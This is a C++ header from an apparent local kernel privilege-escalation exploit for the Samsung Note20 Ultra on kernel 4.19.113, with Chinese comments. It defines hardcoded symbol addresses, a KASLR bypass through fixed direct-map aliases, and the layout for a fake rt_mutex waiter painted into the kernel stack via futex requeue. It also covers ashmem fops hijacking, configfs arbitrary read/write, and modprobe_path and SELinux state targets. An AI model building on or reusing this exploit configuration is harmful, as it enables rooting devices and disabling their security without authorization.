#pragma once
#include <atomic>
#include "tools.h"

// Note20U (SM-N9860 / N9860ZCSDHYD1 / 4.19.113-964403) link-time addresses.
inline std::vector<unsigned long> WAITER;
constexpr unsigned long WAITER_LAYOUT_CNT = 3;
inline std::vector<std::vector<unsigned long>> waiter_layout(WAITER_LAYOUT_CNT);

inline unsigned long LINK_DATA_START = 0xffffff800b34400cUL;  // .bss start (vmlinux.elf)
inline unsigned long LINK_BSS_START  = 0xffffff800b34400cUL;
inline unsigned long LINK_BSS_STOP   = 0xffffff800c34400cUL;  // image end candidate
constexpr unsigned long LINK_TEXT    = 0xffffff8008080000UL;  // _text
constexpr unsigned long LINK_INIT_TASK = 0xffffff800ac2f9c0UL; // init_task
inline unsigned long LINK_LOCK_START = LINK_BSS_STOP - 0x800UL;
constexpr unsigned long LINK_SLOT_SIZE = 0x40UL;
constexpr unsigned long LINK_SLOT_MAX  = 62UL;
constexpr unsigned long LINK_TCPMEM_DATA = 0xffffff800b2dd358UL; // ipv4_table 里 tcp_mem 项的 .data 字段（重定位确认）
constexpr unsigned long LINK_MODPROBE_DATA = 0xffffff800ac3ded0UL;
inline unsigned long LINK_SELINUX_STATE = 0xffffff800c54a000UL;

constexpr unsigned long LINK_TEXTOFF = 0x80000UL;
constexpr unsigned long MIN_SLIDE = 0;
constexpr unsigned long MAX_SLIDE = 0;
constexpr unsigned long PERF_MAXP = 0;

/* ================================================================
 * 直映射旁路（2026-12-12，替代 KASLR slide 泄露）
 * ----------------------------------------------------------------
 * Note20U 的 KASLR 只随机虚拟地址（CONFIG_RANDOMIZE_BASE=y 但
 * CONFIG_ARM64_RANDOMIZE_TEXT_OFFSET 未开），物理加载与直映射都固定：
 *   DIRECT_MAP_BASE    = 0xffffffc000000000  （三星 39-bit 非标准布局，直映射在
 *                        内核区之上，不是 k40/OPPO 的 0xffffff8000000000）
 *   P0_KERNEL_PHYS_LOAD = 0xa0260000          （phys(_text)，来自解锁 c2q 参考机
 *                        /proc/iomem 的 "Kernel code" 段；不是 0x80080000）
 *   P0_PHYS_OFFSET      = 0x80000000          （memstart / DDR base）
 * 因此每个内核符号都有一个与 slide 无关的固定直映射别名：
 *   pad(link) = link + PAD_OFFSET
 * 把 kaslr_slide 设成 PAD_OFFSET，现有 `addr + kaslr_slide` 全部自动变成直映射别名，
 * 从而彻底绕开 slide 泄露（写原语 / fops 劫持 / configfs ARW / modprobe_path 全走直映射）。
 * ================================================================ */
constexpr unsigned long DIRECT_MAP_BASE    = 0xffffffc000000000UL;
constexpr unsigned long P0_PHYS_OFFSET     = 0x80000000UL;
constexpr unsigned long P0_KERNEL_PHYS_LOAD = 0xa0260000UL;
constexpr unsigned long PAD_OFFSET =
    DIRECT_MAP_BASE + (P0_KERNEL_PHYS_LOAD - P0_PHYS_OFFSET) - LINK_TEXT;

inline unsigned long kaslr_slide = 0;

inline unsigned long SLOT = 0;
inline unsigned long LOCK = 0;
// 设为非 0 时，写原语用真实 pi_mutex 作假 waiter->lock（过 gate `waiter->lock == lock`）。
// 默认 0 = 用 .bss scratch lock（Note20U block 路径下 gate 必挂）。
inline unsigned long LOCK_OVERRIDE = 0;
inline unsigned long INIT_TASK = 0;
// rt_mutex_adjust_prio_chain() 在 requeue 后若发现 lock->owner==NULL，会对
// rt_mutex_top_waiter(lock)->task 调用 wake_up_process()。假 waiter 被插入我们
// 的空 scratch lock 后就是 top waiter，因此这里必须放一个可以安全唤醒的真实
// task_struct（用 main 自己的 task，try_to_wake_up 会因 TASK_RUNNING 快速返回）。
// 0 时回退到 INIT_TASK，仅用于不需要 requeue 的旧诊断路径。
inline unsigned long WAKE_TASK = 0;
// Extra qwords copied into fpsimd vregs after the first 10 fake-waiter qwords.
// WAITER[10..61] lands at waiter_addr+0x50..waiter_addr+0x1ef in W's kernel stack.
inline unsigned long WAITER_EXTRA[52] = {};
// 置 true 后，W 完成本次 SIGUSR1 涂栈后不再回到 cv.wait(避免更深的内核栈帧
// 覆盖 waiter 后面的扩展 payload)，而是在用户态原地自旋，保留整块 512B 栈数据。
inline std::atomic<bool> PARK_WAITER{};
inline bool FSYNC_LOG = false;
// After the link writes: paint an arbitrary 512-byte fpsimd block without
// running a consumer, so the first 128 persistent kernel-stack bytes can hold
// a complete fake subprocess_info (which overlaps the fake-waiter fields).
inline std::atomic<bool> RAW_PAINT{};
inline unsigned long PAINT[64] = {};
inline unsigned long VICTIM = 0;
inline unsigned long PAYLOAD = 0;
inline unsigned long frq = rdcntfrq();

// rt_sigreturn lane
constexpr unsigned long VREGS_OFF = 16;
// Note20U (N9860ZCSDHYD1 / 4.19.113-964403) 实测内核栈几何（对 vmlinux.elf 反汇编）：
//   __arm64_sys_rt_sigreturn: stp [sp,#-0x60]! + sub sp,#0x240，fpsimd vregs 拷贝目标 = sp+0x20 (512B)
//     => fpsimd 深度 = 0x60 + 0x240 - 0x20 = 0x280
//   __arm64_sys_futex: sub sp,#0x70 ; do_futex: sub sp,#0x1e0，
//     rt_mutex_init_waiter(x0=sp+0xc0) => waiter 深度 = 0x70 + 0x1e0 - 0xc0 = 0x190
//   => fpsimd_vregs = waiter - 0xF0  （FPSIMD 拷贝起点在 waiter 下方 0xF0，覆盖 waiter..waiter+0x110）
//   => WAITER_IDX = 0xF0 / 8 = 30
// 注意：clean QEMU 4.19（GDB 实测 fpsimd = waiter + 0x18）与真机布局不同，不能套用；
//       DBY 原始值 26 是 MatePad11(4.19.157, futex_wait_requeue_pi 未内联) 的标定，真机必须用 30。
inline int WAITER_IDX = 2;           // panic 日志实测：fpsimd 拷贝目标=waiter-0x10。WAITER_IDX=1 会 spinlock 死锁（LR:rt_mutex_adjust_prio_chain+0x10c），故保持 2
constexpr unsigned int WANT_PGOFF = 0xF60U;
constexpr unsigned long FRAME_OFF = 0x80UL;
constexpr unsigned long MAP_FILE_LEN = 0x20000UL;
constexpr unsigned long SS_SIZE = 0x10000UL;
inline int store_fd = -1;
inline const char* STORE_PATH = "/data/local/tmp/erblk";
constexpr unsigned long STORE_FILE_SIZE = 0x400000UL;

extern "C" {
inline std::atomic<unsigned long> sigframe = 0;
inline bool check_mode = false;
}
inline std::atomic<bool> w_done{};

/* ================================================================
 * misc/simple_attr 载体（GhostSam io_submit 思路）
 * 受限写只写 misc_list 数据指针；函数指针用 SKB 堆喷放进可控页，绕开寄生写。
 * 结构偏移全部对 vmlinux.elf 反汇编确认（misc_open / simple_attr_read/write）。
 * ================================================================ */

/* struct miscdevice（[D] misc_open 的 list 遍历 / minor / fops） */
constexpr int MISC_MINOR_OFF      = 0x00;
constexpr int MISC_NAME_OFF       = 0x08;
constexpr int MISC_FOPS_OFF       = 0x10;
constexpr int MISC_LIST_OFF       = 0x18;   /* list_head.next */
constexpr int MISC_LIST_PREV_OFF  = 0x20;   /* list_head.prev */
constexpr int MISC_PARENT_OFF     = 0x28;
constexpr int MISC_NODENAME_OFF   = 0x40;
constexpr int MISC_MODE_OFF       = 0x48;
constexpr int MISC_OBJECT_SIZE    = 0x50;

/* struct simple_attr（[D] simple_attr_read/write：get@0 set@8 data@0x40 fmt@0x48 mutex@0x50） */
constexpr int SA_GET_OFF      = 0x00;
constexpr int SA_SET_OFF      = 0x08;
constexpr int SA_GET_BUF_OFF  = 0x10;
constexpr int SA_SET_BUF_OFF  = 0x28;
constexpr int SA_DATA_OFF     = 0x40;
constexpr int SA_FMT_OFF      = 0x48;
constexpr int SA_MUTEX_OFF    = 0x50;

/* struct file（[D] misc_open：file->f_op=0x28，file->private_data=0x108） */
constexpr int FILE_FOP_OFF           = 0x28;
constexpr int FILE_PRIVATE_DATA_OFF  = 0x108;

/* debugfs_u64（Samsung 4.19 简化版，data 即 u64*，无 struct 包裹）：
 *   get(data,val) { *val = *(u64*)data; }  set(data,val) { *(u64*)data = val; } */

/* 符号（base = 0xffffff8008080000） */
inline unsigned long LINK_MISC_LIST          = 0xffffff800accd650UL; /* misc_list */
inline unsigned long LINK_UINPUT_MISC        = 0xffffff800ad417d8UL; /* uinput_misc */
inline unsigned long LINK_SIMPLE_ATTR_READ   = 0xffffff8008313ae4UL;
inline unsigned long LINK_SIMPLE_ATTR_WRITE  = 0xffffff8008313becUL;
inline unsigned long LINK_DEBUGFS_U64_GET    = 0xffffff8008483044UL;
inline unsigned long LINK_DEBUGFS_U64_SET    = 0xffffff800848305cUL;
inline unsigned long LINK_DEFAULT_LLSEEK     = 0xffffff80082da45cUL;
inline unsigned long LINK_FMT_U64            = 0xffffff8009dfdb08UL; /* "%llu\n" */

constexpr int UINPUT_MINOR = 223;             /* 0xdf，[S] uinput_misc->minor */
constexpr unsigned long LINK_MODPROBE_PATH = 0xffffff800ac3ded0UL;    /* modprobe_path */

/* ============ k40 风格：ashmem_misc.fops 单指针劫持 + configfs ARW ============ */
/* 符号从 vmlinux.elf 复核（check_ashmem.py）。fake fops 放 SKB 直映射页，避开 misc_list 遍历。 */
inline unsigned long LINK_ASHMEM_MISC       = 0xffffff800ad65118UL; /* ashmem_misc */
inline unsigned long LINK_ASHMEM_MISC_FOPS  = 0xffffff800ad65128UL; /* ashmem_misc + 0x10 = .fops */
inline unsigned long LINK_ASHMEM_FOPS       = 0xffffff8009b6c300UL;
inline unsigned long LINK_CONFIGFS_READ     = 0xffffff8008396054UL; /* configfs_read_file */
inline unsigned long LINK_CONFIGFS_WRITE    = 0xffffff8008396554UL; /* configfs_write_bin_file */
inline unsigned long LINK_GENERIC_SPLICE    = 0xffffff800831fa64UL; /* generic_file_splice_read */
inline unsigned long LINK_NOOP_LLSEEK       = 0xffffff80082da43cUL;
inline unsigned long LINK_ASHMEM_IOCTL      = 0xffffff8008f566d4UL;
inline unsigned long LINK_ASHMEM_COMPAT_IOCTL = 0xffffff8008f56f64UL;
inline unsigned long LINK_ASHMEM_MMAP       = 0xffffff8008f56fbcUL;
inline unsigned long LINK_ASHMEM_OPEN       = 0xffffff8008f5713cUL;
inline unsigned long LINK_ASHMEM_RELEASE    = 0xffffff8008f571c4UL;
inline unsigned long LINK_ASHMEM_SHOW_FDINFO= 0xffffff8008f572c4UL;

/* file_operations 槽偏移（4.19） */
constexpr int FOPS_OWNER_OFF          = 0x00;
constexpr int FOPS_LLSEEK_OFF        = 0x08;
constexpr int FOPS_READ_OFF          = 0x10;
constexpr int FOPS_WRITE_OFF         = 0x18;
constexpr int FOPS_READ_ITER_OFF     = 0x20;
constexpr int FOPS_WRITE_ITER_OFF    = 0x28;
constexpr int FOPS_IOCTL_OFF         = 0x48;
constexpr int FOPS_COMPAT_IOCTL_OFF  = 0x50;
constexpr int FOPS_MMAP_OFF          = 0x58;
constexpr int FOPS_OPEN_OFF          = 0x68;
constexpr int FOPS_RELEASE_OFF       = 0x78;
constexpr int FOPS_SPLICE_READ_OFF   = 0xc0;
constexpr int FOPS_SHOW_FDINFO_OFF   = 0xd8;

/* configfs_buffer 槽偏移（4.19，ashmem name 复用） */
constexpr int CFG_PAGE_OFF           = 16;
constexpr int CFG_NEEDS_READ_FILL_OFF= 0x60;
constexpr int CFG_BIN_BUFFER_OFF     = 0x68;
constexpr int CFG_BIN_BUFFER_SIZE_OFF= 0x70;
constexpr int CFG_CB_MAX_SIZE_OFF    = 0x74;

#define ASHMEM_SET_NAME 0x41007701  /* _IOW(0x77, 1, char[256])，Samsung ASHMEM_NAME_LEN=256 */
